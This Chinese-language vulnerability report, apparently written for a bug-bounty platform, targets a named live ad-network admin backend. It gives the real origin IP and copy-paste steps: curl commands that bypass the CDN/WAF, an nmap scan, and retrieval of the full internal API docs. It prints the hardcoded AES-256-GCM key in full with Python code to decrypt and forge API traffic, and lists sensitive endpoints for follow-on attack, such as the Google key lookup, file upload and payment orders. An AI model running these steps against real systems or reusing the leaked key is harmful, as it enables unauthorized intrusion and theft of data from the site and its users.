## 漏洞定位
T1 广告联盟生产管理后台 `officialadmin.t1t1.com` 由 91ddos Xcdn 前置抗D/WAF，但真实源站 `18.138.108.53`（AWS ap-southeast-1）对公网直接开放 80/443，且 nginx vhost 接受 `Host: officialadmin.t1t1.com`，返回与 CDN 完全一致的 admin 前端构建与后端接口文档。验证者可用 `--resolve` 直连源站，整体旁路 CDN 的 WAF/抗D，直接对源站做接口、口令与上传验证。

同时该后台把 API 请求/响应统一加密所用的 AES-256-GCM 密钥硬编码在前端 JS（`assets/index-BR6rGui3.js`，hex=`d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a`）。任何访问者都能提取该密钥，离线解密全部接口报文，并按同一协议构造合法加密请求。

## 前置条件
1. 知道源站 IP（本报告已给出 `18.138.108.53`）。
2. 目标 nginx 未对源站做 Host 白名单/仅允许 CDN 回源。
3. 本机可出网直连该 IP（必要时走平台记录代理）。

## 复现步骤（照抄即可）

### ① 直连源站读生产前端配置（证明源站接受该 Host）
```bash
curl -sk --resolve officialadmin.t1t1.com:443:18.138.108.53 https://officialadmin.t1t1.com/app.config.js
```
判据：HTTP 200，body 为 `window.__PRODUCTION__ADMIN__CONF__={"VITE_GLOB_APP_TITLE":"admin",...}`，且与 CDN 版字节一致。一致 = 源站直接接受该 Host 并返回生产配置 = CDN 被绕过。

### ② 直连后端接口文档（证明后端接口可直连、文档更全）
```bash
curl -sk --resolve officialadmin.t1t1.com:443:18.138.108.53 https://officialadmin.t1t1.com/api/admin-api/system/v3/api-docs -o apidocs.json
```
判据：HTTP 200，约 387KB，`info.title=系统服务模块 API`，为 ad-system-server 微服务接口文档，paths 数量 291（CDN 缓存版仅 55）。

### ③ 源站端口暴露确认
```bash
nmap -Pn -sT -p 22,80,443,3306,3307,6379,8848,8858,9200,9300,8761,8080,8081,8443,2375,2376,6443,5432,27017,11211,5672,15672,15212 18.138.108.53
```
判据：`80/tcp open`、`443/tcp open`，其余 filtered（源站仅 web 面公网暴露，DB/缓存/中间件端口未开放）。

### ④ 提取前端硬编码 AES-256-GCM 密钥并解密报文
```bash
curl -sk https://officialadmin.t1t1.com/assets/index-BR6rGui3.js -o index.js
grep -oE 'Uint8Array.from\(\[[0-9, ]+\]\)' index.js | head
```
密钥 32 字节 hex = `d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a`。协议：`encryptForJavaGcm`/AES-256-GCM，iv/nonce = 密文前 12 字节，无 AAD，输出 base64。

Python 解密（pycryptodome）：
```python
from Crypto.Cipher import AES
import base64
key = bytes.fromhex("d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a")
raw = base64.b64decode(body)
nonce, ct, tag = raw[:12], raw[12:-16], raw[-16:]
pt = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
print(pt.decode())
```
验证判据：
- 用该密钥解密 `config/getConfigByKey` 响应 → 得到 `{"code":10,"msg":"非法token"}`，说明密钥有效（能正确解密服务端响应）。
- 未加密 POST `/whitelist/getWhitelistPage` → 服务端返回明文 `DECRYPT_FAIL`，证明该密钥即为服务端对称密钥（明文请求无法通过解密层）。

### ⑤ 后续攻击面（由 ② 文档暴露的敏感接口）
knife4j/SpringDoc 接口文档（`/api/doc.html`、`/api/v3/api-docs/swagger-config`、`/api/admin-api/*/v3/api-docs`）无需 token 公网可读，完整暴露 ad-auth/ad-system/ad-payment 三微服务的登录、配置读取（`/config/getConfigByKey`）、谷歌密钥（`/user/getGoogleKey`）、白名单（`/whitelist/getWhitelistPage`）、文件上传（`/common/uploadFile`）、充值订单（`/pay/getRechargeOrderPage`）等接口及参数模型。

## 常见失败原因
1. 未加 `--resolve` 或未指定 `Host: officialadmin.t1t1.com`，导致源站默认站点返回 404/宝塔默认页。
2. 走了本地代理或 CDN 仍拦截时，用 `--noproxy '*'` 或平台记录代理直连源站。
3. nmap 大量端口被 filtered 属正常（仅 80/443 开放），不要误判为不可达——先确认 80/443 open 即可。
4. 密钥提取失败：确认抓的是 `assets/index-BR6rGui3.js`（不同构建 hash 会变，先用 HTML 里引用定位最新 bundle 再 grep）。
5. 解密报 MAC check failed：确认 nonce 取密文前 12 字节、无 AAD、tag 取末 16 字节，且 body 去掉了外层引号（部分接口返回带引号 base64）。